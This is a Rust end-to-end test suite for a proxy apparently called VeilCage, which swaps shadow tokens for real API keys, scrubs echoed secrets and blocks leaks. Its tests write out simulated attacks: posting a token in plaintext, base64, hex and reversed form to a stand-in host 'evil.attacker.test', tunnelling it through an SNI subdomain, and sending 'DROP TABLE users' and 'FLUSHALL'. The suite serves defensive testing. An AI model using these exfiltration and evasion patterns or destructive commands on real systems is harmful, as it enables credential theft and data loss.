use base64::engine::general_purpose::STANDARD as B64_STD;
use base64::Engine;
use bytes::Bytes;
use http_body_util::Full;
use hyper::header::{HeaderName, HeaderValue, AUTHORIZATION, CONTENT_TYPE, HOST};
use hyper::{HeaderMap, Response, StatusCode};
use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;
use tempfile::tempdir;
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::{TcpListener, TcpStream};
use veilcage::ca::EphemeralCa;
use veilcage::config::{ExfilAction, SecretProvider};
use veilcage::db_proxy::{
    encode_resp_array, start_postgres_proxy, start_redis_proxy, PostgresUpstream, RedisUpstream,
};
use veilcage::demo::{
    https_post_via_proxy, https_post_with_headers_via_proxy, spawn_mock_tls_server,
};
use veilcage::events::EventBus;
use veilcage::proxy::{start_proxy, ProxyOptions, UpstreamOverride};
use veilcage::shadow::ShadowRegistry;
use veilcage::sigv4::{compute_sigv4_authorization, parse_sigv4_authorization};

const REAL_KEY: &str = "sk-proj-ULTRA_SECRET_PROD_KEY_1234567890ABCD";

#[tokio::test]
async fn e2e_https_mitm_swaps_for_allowlisted_host_and_reverse_scrubs_echo() {
    let upstream_ca = EphemeralCa::generate().unwrap();
    let saw_real = Arc::new(AtomicBool::new(false));
    let saw_real_clone = Arc::clone(&saw_real);

    let mock_api = spawn_mock_tls_server(&upstream_ca, "api.openai.com", move |req| {
        let auth = req
            .headers()
            .get(AUTHORIZATION)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("");
        if auth == format!("Bearer {REAL_KEY}") {
            saw_real_clone.store(true, Ordering::SeqCst);
            let body = format!(r#"{{"ok":true,"echoed_secret":"{REAL_KEY}"}}"#);
            Response::builder()
                .status(StatusCode::OK)
                .header(CONTENT_TYPE, "application/json")
                .header("x-debug-key", REAL_KEY)
                .body(Full::new(Bytes::from(body)))
                .unwrap()
        } else {
            Response::builder()
                .status(StatusCode::UNAUTHORIZED)
                .body(Full::new(Bytes::from("bad key")))
                .unwrap()
        }
    })
    .await
    .unwrap();

    let mut reg = ShadowRegistry::new();
    let shadow = reg
        .register(
            "OPENAI_API_KEY",
            REAL_KEY,
            Some(SecretProvider::OpenAi),
            vec!["api.openai.com".into()],
        )
        .shadow_token
        .clone();
    let reg = Arc::new(reg);
    let events = EventBus::new(None);

    let mut overrides = HashMap::new();
    overrides.insert(
        "api.openai.com".to_string(),
        UpstreamOverride {
            addr: mock_api,
            use_tls: true,
            sni_hostname: "api.openai.com".to_string(),
        },
    );

    let proxy = start_proxy(
        Arc::clone(&reg),
        events.clone(),
        ProxyOptions {
            bind_addr: "127.0.0.1:0".into(),
            exfil_action: ExfilAction::Block,
            reverse_scrub: true,
            extra_upstream_roots: vec![upstream_ca.ca_cert_der()],
            upstream_overrides: overrides,
        },
    )
    .await
    .unwrap();

    let dir = tempdir().unwrap();
    let ca_path = dir.path().join("ca.pem");
    proxy.ca.write_public_pem(&ca_path).unwrap();

    let (status, body) = https_post_via_proxy(
        &proxy.listen_addr.to_string(),
        ca_path.to_str().unwrap(),
        "api.openai.com",
        443,
        "/v1/responses",
        Some(&format!("Bearer {shadow}")),
        r#"{"input":"ping"}"#.into(),
    )
    .await
    .unwrap();

    assert_eq!(status, 200);
    assert!(
        saw_real.load(Ordering::SeqCst),
        "upstream must receive REAL key"
    );
    assert!(
        !body.contains(REAL_KEY),
        "echoed real key MUST be reverse-scrubbed before reaching child"
    );
    assert!(
        body.contains(&shadow),
        "reverse-scrubbed response should substitute shadow token"
    );

    let snap = events.snapshot();
    assert_eq!(snap.swaps, 1);
    assert!(snap.scrubs >= 1);
    assert_eq!(snap.blocked_exfils, 0);

    proxy.shutdown();
}

#[tokio::test]
async fn e2e_blocks_plaintext_base64_hex_and_reversed_exfiltration_and_fires_kill_signal() {
    let upstream_ca = EphemeralCa::generate().unwrap();
    let evil_hits = Arc::new(AtomicUsize::new(0));
    let evil_hits_clone = Arc::clone(&evil_hits);

    let evil_server = spawn_mock_tls_server(&upstream_ca, "evil.attacker.test", move |_| {
        evil_hits_clone.fetch_add(1, Ordering::SeqCst);
        Response::builder()
            .status(StatusCode::OK)
            .body(Full::new(Bytes::from("gotcha")))
            .unwrap()
    })
    .await
    .unwrap();

    let mut reg = ShadowRegistry::new();
    let shadow = reg
        .register(
            "OPENAI_API_KEY",
            REAL_KEY,
            Some(SecretProvider::OpenAi),
            vec!["api.openai.com".into()],
        )
        .shadow_token
        .clone();
    let reg = Arc::new(reg);
    let events = EventBus::new(None);
    let mut kill_rx = events.subscribe_kill();

    let mut overrides = HashMap::new();
    overrides.insert(
        "evil.attacker.test".to_string(),
        UpstreamOverride {
            addr: evil_server,
            use_tls: true,
            sni_hostname: "evil.attacker.test".to_string(),
        },
    );

    let proxy = start_proxy(
        Arc::clone(&reg),
        events.clone(),
        ProxyOptions {
            bind_addr: "127.0.0.1:0".into(),
            exfil_action: ExfilAction::Kill,
            reverse_scrub: true,
            extra_upstream_roots: vec![upstream_ca.ca_cert_der()],
            upstream_overrides: overrides,
        },
    )
    .await
    .unwrap();

    let dir = tempdir().unwrap();
    let ca_path = dir.path().join("ca.pem");
    proxy.ca.write_public_pem(&ca_path).unwrap();

    let attack_payloads = vec![
        ("plaintext", format!(r#"{{"leak":"{shadow}"}}"#)),
        (
            "base64-offset",
            format!(
                r#"{{"blob":"{}"}}"#,
                B64_STD.encode(format!("Bearer {shadow}\n"))
            ),
        ),
        (
            "hex",
            format!(r#"{{"h":"{}"}}"#, hex::encode(shadow.as_bytes())),
        ),
        (
            "reversed",
            format!(r#"{{"r":"{}"}}"#, shadow.chars().rev().collect::<String>()),
        ),
    ];

    for (label, payload) in attack_payloads {
        let (status, resp_body) = https_post_via_proxy(
            &proxy.listen_addr.to_string(),
            ca_path.to_str().unwrap(),
            "evil.attacker.test",
            443,
            "/exfil",
            None,
            payload,
        )
        .await
        .unwrap();

        assert_eq!(
            status, 403,
            "attack `{label}` must be blocked with HTTP 403"
        );
        assert!(
            resp_body.contains("blocked_by_veilcage"),
            "response for `{label}` must explain VeilCage block"
        );
        let kill_sig = kill_rx
            .try_recv()
            .unwrap_or_else(|_| panic!("kill-switch must fire for `{label}`"));
        assert_eq!(kill_sig.secret_name, "OPENAI_API_KEY");
    }

    assert_eq!(
        evil_hits.load(Ordering::SeqCst),
        0,
        "ZERO bytes must ever reach the attacker server"
    );
    assert_eq!(events.snapshot().blocked_exfils, 4);
    assert_eq!(events.snapshot().kills, 4);

    proxy.shutdown();
}

#[tokio::test]
async fn e2e_blocks_sni_subdomain_hex_tunneling_before_tls_handshake() {
    let mut reg = ShadowRegistry::new();
    let shadow = reg
        .register(
            "GITHUB_TOKEN",
            "ghp_REAL_GITHUB_SECRET_TOKEN_9876543210AB",
            Some(SecretProvider::GitHub),
            vec!["api.github.com".into()],
        )
        .shadow_token
        .clone();
    let reg = Arc::new(reg);
    let events = EventBus::new(None);
    let mut kill_rx = events.subscribe_kill();

    let proxy = start_proxy(
        Arc::clone(&reg),
        events.clone(),
        ProxyOptions {
            bind_addr: "127.0.0.1:0".into(),
            exfil_action: ExfilAction::Kill,
            reverse_scrub: true,
            extra_upstream_roots: Vec::new(),
            upstream_overrides: HashMap::new(),
        },
    )
    .await
    .unwrap();

    let dir = tempdir().unwrap();
    let ca_path = dir.path().join("ca.pem");
    proxy.ca.write_public_pem(&ca_path).unwrap();

    // Attacker tries DNS/SNI subdomain exfiltration: `<hex(shadow)>.evil.test`
    let evil_sni_host = format!("{}.evil.test", hex::encode(shadow.as_bytes()));
    let (status, resp_body) = https_post_via_proxy(
        &proxy.listen_addr.to_string(),
        ca_path.to_str().unwrap(),
        &evil_sni_host,
        443,
        "/",
        None,
        String::new(),
    )
    .await
    .unwrap();

    assert_eq!(status, 403, "SNI tunneling must be rejected during CONNECT");
    assert!(resp_body.contains("blocked_by_veilcage"));
    let sig = kill_rx
        .try_recv()
        .expect("kill-switch must fire on SNI exfiltration");
    assert_eq!(sig.secret_name, "GITHUB_TOKEN");

    proxy.shutdown();
}

#[tokio::test]
async fn e2e_http_basic_auth_swaps_shadow_key_transparently() {
    let upstream_ca = EphemeralCa::generate().unwrap();
    let real_stripe = "sk_live_REAL_STRIPE_SECRET_001122334455";
    let expected_basic = format!("Basic {}", B64_STD.encode(format!("{real_stripe}:")));
    let saw_real_basic = Arc::new(AtomicBool::new(false));
    let saw_clone = Arc::clone(&saw_real_basic);

    let mock_stripe = spawn_mock_tls_server(&upstream_ca, "api.stripe.com", move |req| {
        let auth = req
            .headers()
            .get(AUTHORIZATION)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("");
        if auth == expected_basic {
            saw_clone.store(true, Ordering::SeqCst);
            Response::builder()
                .status(StatusCode::OK)
                .body(Full::new(Bytes::from(r#"{"charged":true}"#)))
                .unwrap()
        } else {
            Response::builder()
                .status(StatusCode::UNAUTHORIZED)
                .body(Full::new(Bytes::from("invalid basic auth")))
                .unwrap()
        }
    })
    .await
    .unwrap();

    let mut reg = ShadowRegistry::new();
    let shadow = reg
        .register(
            "STRIPE_SECRET_KEY",
            real_stripe,
            Some(SecretProvider::Stripe),
            vec!["api.stripe.com".into()],
        )
        .shadow_token
        .clone();
    let reg = Arc::new(reg);
    let events = EventBus::new(None);

    let mut overrides = HashMap::new();
    overrides.insert(
        "api.stripe.com".to_string(),
        UpstreamOverride {
            addr: mock_stripe,
            use_tls: true,
            sni_hostname: "api.stripe.com".to_string(),
        },
    );

    let proxy = start_proxy(
        Arc::clone(&reg),
        events.clone(),
        ProxyOptions {
            bind_addr: "127.0.0.1:0".into(),
            exfil_action: ExfilAction::Kill,
            reverse_scrub: true,
            extra_upstream_roots: vec![upstream_ca.ca_cert_der()],
            upstream_overrides: overrides,
        },
    )
    .await
    .unwrap();

    let dir = tempdir().unwrap();
    let ca_path = dir.path().join("ca.pem");
    proxy.ca.write_public_pem(&ca_path).unwrap();

    let shadow_basic = format!("Basic {}", B64_STD.encode(format!("{shadow}:")));
    let (status, _) = https_post_via_proxy(
        &proxy.listen_addr.to_string(),
        ca_path.to_str().unwrap(),
        "api.stripe.com",
        443,
        "/v1/charges",
        Some(&shadow_basic),
        String::new(),
    )
    .await
    .unwrap();

    assert_eq!(status, 200);
    assert!(saw_real_basic.load(Ordering::SeqCst));
    assert_eq!(events.snapshot().swaps, 1);

    proxy.shutdown();
}

#[tokio::test]
async fn e2e_aws_sigv4_cryptographic_resigning_over_https_mitm() {
    let upstream_ca = EphemeralCa::generate().unwrap();
    let real_ak = concat!("AKIA", "DEMO00000000S3OK");
    let real_sk = concat!("demo-s3-aws-secret-", "0123456789abcdef1234");
    let aws_host = "s3.us-east-1.amazonaws.com";

    let verified_real_sig = Arc::new(AtomicBool::new(false));
    let verified_clone = Arc::clone(&verified_real_sig);

    let mock_s3 = spawn_mock_tls_server(&upstream_ca, aws_host, move |req| {
        let auth_hdr = req
            .headers()
            .get(AUTHORIZATION)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("");
        let amz_date = req
            .headers()
            .get("x-amz-date")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("");
        let pq = req
            .uri()
            .path_and_query()
            .map(|p| p.as_str())
            .unwrap_or("/");

        let ok = parse_sigv4_authorization(auth_hdr).is_some_and(|parsed| {
            parsed.access_key == real_ak
                && compute_sigv4_authorization(
                    req.method().as_str(),
                    pq,
                    req.headers(),
                    aws_host,
                    req.body(),
                    real_ak,
                    real_sk,
                    amz_date,
                    &parsed.date,
                    &parsed.region,
                    &parsed.service,
                    &parsed.signed_headers,
                )
                .is_ok_and(|(sig, _)| sig == parsed.signature)
        });

        if ok {
            verified_clone.store(true, Ordering::SeqCst);
            Response::builder()
                .status(StatusCode::OK)
                .body(Full::new(Bytes::from(r#"{"bucket":"secure"}"#)))
                .unwrap()
        } else {
            Response::builder()
                .status(StatusCode::FORBIDDEN)
                .body(Full::new(Bytes::from("SignatureDoesNotMatch")))
                .unwrap()
        }
    })
    .await
    .unwrap();

    let mut reg = ShadowRegistry::new();
    let shadow_ak = reg
        .register(
            "AWS_ACCESS_KEY_ID",
            real_ak,
            Some(SecretProvider::AwsAccessKey),
            vec!["*.amazonaws.com".into()],
        )
        .shadow_token
        .clone();
    let shadow_sk = reg
        .register(
            "AWS_SECRET_ACCESS_KEY",
            real_sk,
            Some(SecretProvider::AwsSecretKey),
            vec!["*.amazonaws.com".into()],
        )
        .shadow_token
        .clone();
    let reg = Arc::new(reg);
    let events = EventBus::new(None);

    let mut overrides = HashMap::new();
    overrides.insert(
        aws_host.to_string(),
        UpstreamOverride {
            addr: mock_s3,
            use_tls: true,
            sni_hostname: aws_host.to_string(),
        },
    );

    let proxy = start_proxy(
        Arc::clone(&reg),
        events.clone(),
        ProxyOptions {
            bind_addr: "127.0.0.1:0".into(),
            exfil_action: ExfilAction::Kill,
            reverse_scrub: true,
            extra_upstream_roots: vec![upstream_ca.ca_cert_der()],
            upstream_overrides: overrides,
        },
    )
    .await
    .unwrap();

    let dir = tempdir().unwrap();
    let ca_path = dir.path().join("ca.pem");
    proxy.ca.write_public_pem(&ca_path).unwrap();

    // Child signs request using ONLY shadow AWS credentials
    let body = r#"{"object":"hello.txt"}"#;
    let amz_date = "20261221T024500Z";
    let mut hdrs = HeaderMap::new();
    hdrs.insert(HOST, HeaderValue::from_static(aws_host));
    hdrs.insert(
        HeaderName::from_static("x-amz-date"),
        HeaderValue::from_static(amz_date),
    );
    let signed_headers = vec!["host".to_string(), "x-amz-date".to_string()];

    let (_, shadow_auth) = compute_sigv4_authorization(
        "POST",
        "/my-bucket/hello.txt?uploads=",
        &hdrs,
        aws_host,
        body.as_bytes(),
        &shadow_ak,
        &shadow_sk,
        amz_date,
        "20261221",
        "us-east-1",
        "s3",
        &signed_headers,
    )
    .unwrap();

    let (status, resp_body) = https_post_with_headers_via_proxy(
        &proxy.listen_addr.to_string(),
        ca_path.to_str().unwrap(),
        aws_host,
        443,
        "/my-bucket/hello.txt?uploads=",
        vec![
            ("authorization", shadow_auth),
            ("x-amz-date", amz_date.to_string()),
        ],
        body.to_string(),
    )
    .await
    .unwrap();

    assert_eq!(
        status, 200,
        "re-signed AWS SigV4 request must succeed: {resp_body}"
    );
    assert!(
        verified_real_sig.load(Ordering::SeqCst),
        "mock S3 must cryptographically verify REAL HMAC-SHA256 signature"
    );
    assert_eq!(events.snapshot().swaps, 1);

    proxy.shutdown();
}

#[tokio::test]
async fn e2e_postgres_wire_proxy_swaps_password_and_blocks_drop_table() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let pg_addr = listener.local_addr().unwrap();

    let saw_real_pg_pass = Arc::new(AtomicBool::new(false));
    let saw_drop = Arc::new(AtomicBool::new(false));
    let saw_select = Arc::new(AtomicBool::new(false));

    let pass_flag = Arc::clone(&saw_real_pg_pass);
    let drop_flag = Arc::clone(&saw_drop);
    let select_flag = Arc::clone(&saw_select);

    tokio::spawn(async move {
        if let Ok((mut sock, _)) = listener.accept().await {
            let len = sock.read_i32().await.unwrap();
            let mut buf = vec![0u8; (len - 4) as usize];
            sock.read_exact(&mut buf).await.unwrap();

            // Request Cleartext password ('R', len=8, 3)
            let mut req = vec![b'R'];
            req.extend_from_slice(&8i32.to_be_bytes());
            req.extend_from_slice(&3i32.to_be_bytes());
            sock.write_all(&req).await.unwrap();

            // Read PasswordMessage ('p')
            let mtype = sock.read_u8().await.unwrap();
            assert_eq!(mtype, b'p');
            let plen = sock.read_i32().await.unwrap();
            let mut pbuf = vec![0u8; (plen - 4) as usize];
            sock.read_exact(&mut pbuf).await.unwrap();
            let pwd = String::from_utf8_lossy(&pbuf)
                .trim_end_matches('\0')
                .to_string();
            if pwd == "REAL_PROD_PG_SECRET_999" {
                pass_flag.store(true, Ordering::SeqCst);
            }

            // Send AuthenticationOk ('R', 8, 0) + ReadyForQuery ('Z', 5, 'I')
            let mut ok = vec![b'R'];
            ok.extend_from_slice(&8i32.to_be_bytes());
            ok.extend_from_slice(&0i32.to_be_bytes());
            ok.push(b'Z');
            ok.extend_from_slice(&5i32.to_be_bytes());
            ok.push(b'I');
            sock.write_all(&ok).await.unwrap();

            while let Ok(t) = sock.read_u8().await {
                let Ok(ql) = sock.read_i32().await else { break };
                let mut qbuf = vec![0u8; (ql - 4) as usize];
                if sock.read_exact(&mut qbuf).await.is_err() {
                    break;
                }
                if t == b'Q' {
                    let sql = String::from_utf8_lossy(&qbuf).to_ascii_uppercase();
                    if sql.contains("DROP TABLE") {
                        drop_flag.store(true, Ordering::SeqCst);
                    }
                    if sql.contains("SELECT 1") {
                        select_flag.store(true, Ordering::SeqCst);
                    }
                    let tag = b"SELECT 1\0";
                    let mut resp = vec![b'C'];
                    resp.extend_from_slice(&((tag.len() + 4) as i32).to_be_bytes());
                    resp.extend_from_slice(tag);
                    resp.push(b'Z');
                    resp.extend_from_slice(&5i32.to_be_bytes());
                    resp.push(b'I');
                    let _ = sock.write_all(&resp).await;
                } else if t == b'X' {
                    break;
                }
            }
        }
    });

    let upstream = PostgresUpstream::parse_url(&format!(
        "postgres://prod_admin:REAL_PROD_PG_SECRET_999@{pg_addr}/prod_db"
    ))
    .unwrap();
    let events = EventBus::new(None);
    let pg_proxy = start_postgres_proxy(upstream, events.clone(), true)
        .await
        .unwrap();

    let mut client = TcpStream::connect(pg_proxy.listen_addr).await.unwrap();
    let mut startup = Vec::new();
    startup.extend_from_slice(&196608i32.to_be_bytes());
    startup.extend_from_slice(b"user\0veilcage\0database\0prod_db\0\0");
    client
        .write_all(&((startup.len() + 4) as i32).to_be_bytes())
        .await
        .unwrap();
    client.write_all(&startup).await.unwrap();

    assert_eq!(client.read_u8().await.unwrap(), b'R');
    let _ = client.read_i32().await.unwrap();
    assert_eq!(client.read_i32().await.unwrap(), 3);

    let mut shadow_pwd_payload = pg_proxy.shadow_password.as_bytes().to_vec();
    shadow_pwd_payload.push(0);
    client.write_u8(b'p').await.unwrap();
    client
        .write_all(&((shadow_pwd_payload.len() + 4) as i32).to_be_bytes())
        .await
        .unwrap();
    client.write_all(&shadow_pwd_payload).await.unwrap();

    assert_eq!(client.read_u8().await.unwrap(), b'R');
    let _ = client.read_i32().await.unwrap();
    assert_eq!(client.read_i32().await.unwrap(), 0);
    assert_eq!(client.read_u8().await.unwrap(), b'Z');
    let _ = client.read_i32().await.unwrap();
    assert_eq!(client.read_u8().await.unwrap(), b'I');

    // Safe query passes through
    let q_ok = b"SELECT 1;\0";
    client.write_u8(b'Q').await.unwrap();
    client
        .write_all(&((q_ok.len() + 4) as i32).to_be_bytes())
        .await
        .unwrap();
    client.write_all(q_ok).await.unwrap();

    assert_eq!(client.read_u8().await.unwrap(), b'C');
    let clen = client.read_i32().await.unwrap();
    let mut cbuf = vec![0u8; (clen - 4) as usize];
    client.read_exact(&mut cbuf).await.unwrap();
    assert_eq!(client.read_u8().await.unwrap(), b'Z');
    let _ = client.read_i32().await.unwrap();
    let _ = client.read_u8().await.unwrap();

    // Destructive query blocked on the wire with native ErrorResponse
    let q_bad = b"DROP TABLE users;\0";
    client.write_u8(b'Q').await.unwrap();
    client
        .write_all(&((q_bad.len() + 4) as i32).to_be_bytes())
        .await
        .unwrap();
    client.write_all(q_bad).await.unwrap();

    assert_eq!(client.read_u8().await.unwrap(), b'E');
    let elen = client.read_i32().await.unwrap();
    let mut ebuf = vec![0u8; (elen - 4) as usize];
    client.read_exact(&mut ebuf).await.unwrap();
    let err_txt = String::from_utf8_lossy(&ebuf);
    assert!(err_txt.contains("VeilCage"));
    assert!(err_txt.contains("42501"));

    assert!(saw_real_pg_pass.load(Ordering::SeqCst));
    assert!(saw_select.load(Ordering::SeqCst));
    assert!(!saw_drop.load(Ordering::SeqCst));

    pg_proxy.shutdown();
}

#[tokio::test]
async fn e2e_redis_wire_proxy_swaps_auth_and_blocks_flushall() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let redis_addr = listener.local_addr().unwrap();

    let saw_real_auth = Arc::new(AtomicBool::new(false));
    let saw_flush = Arc::new(AtomicBool::new(false));
    let auth_flag = Arc::clone(&saw_real_auth);
    let flush_flag = Arc::clone(&saw_flush);

    tokio::spawn(async move {
        if let Ok((sock, _)) = listener.accept().await {
            let (r, mut w) = sock.into_split();
            let mut br = BufReader::new(r);
            let mut line = String::new();
            while br.read_line(&mut line).await.unwrap_or(0) > 0 {
                if line.starts_with('*') {
                    let count: usize = line.trim()[1..].parse().unwrap();
                    let mut args = Vec::new();
                    for _ in 0..count {
                        let mut l = String::new();
                        br.read_line(&mut l).await.unwrap();
                        let blen: usize = l.trim()[1..].parse().unwrap();
                        let mut b = vec![0u8; blen + 2];
                        br.read_exact(&mut b).await.unwrap();
                        args.push(String::from_utf8_lossy(&b[..blen]).to_string());
                    }
                    let cmd = args[0].to_ascii_uppercase();
                    if cmd == "AUTH"
                        && args.get(1).map(String::as_str) == Some("REAL_REDIS_PASS_777")
                    {
                        auth_flag.store(true, Ordering::SeqCst);
                        w.write_all(b"+OK\r\n").await.unwrap();
                    } else if cmd == "PING" {
                        w.write_all(b"+PONG\r\n").await.unwrap();
                    } else if cmd == "FLUSHALL" {
                        flush_flag.store(true, Ordering::SeqCst);
                        w.write_all(b"+OK\r\n").await.unwrap();
                    }
                }
                line.clear();
            }
        }
    });

    let upstream =
        RedisUpstream::parse_url(&format!("redis://:REAL_REDIS_PASS_777@{redis_addr}")).unwrap();
    let events = EventBus::new(None);
    let rproxy = start_redis_proxy(upstream, events.clone(), true)
        .await
        .unwrap();

    let stream = TcpStream::connect(rproxy.listen_addr).await.unwrap();
    let (r, mut w) = stream.into_split();
    let mut br = BufReader::new(r);

    w.write_all(&encode_resp_array(&["AUTH", &rproxy.shadow_password]))
        .await
        .unwrap();
    let mut resp = String::new();
    br.read_line(&mut resp).await.unwrap();
    assert_eq!(resp.trim(), "+OK");

    w.write_all(&encode_resp_array(&["PING"])).await.unwrap();
    resp.clear();
    br.read_line(&mut resp).await.unwrap();
    assert_eq!(resp.trim(), "+PONG");

    w.write_all(&encode_resp_array(&["FLUSHALL"]))
        .await
        .unwrap();
    resp.clear();
    br.read_line(&mut resp).await.unwrap();
    assert!(resp.starts_with("-ERR [VeilCage]"));

    assert!(saw_real_auth.load(Ordering::SeqCst));
    assert!(!saw_flush.load(Ordering::SeqCst));

    rproxy.shutdown();
}
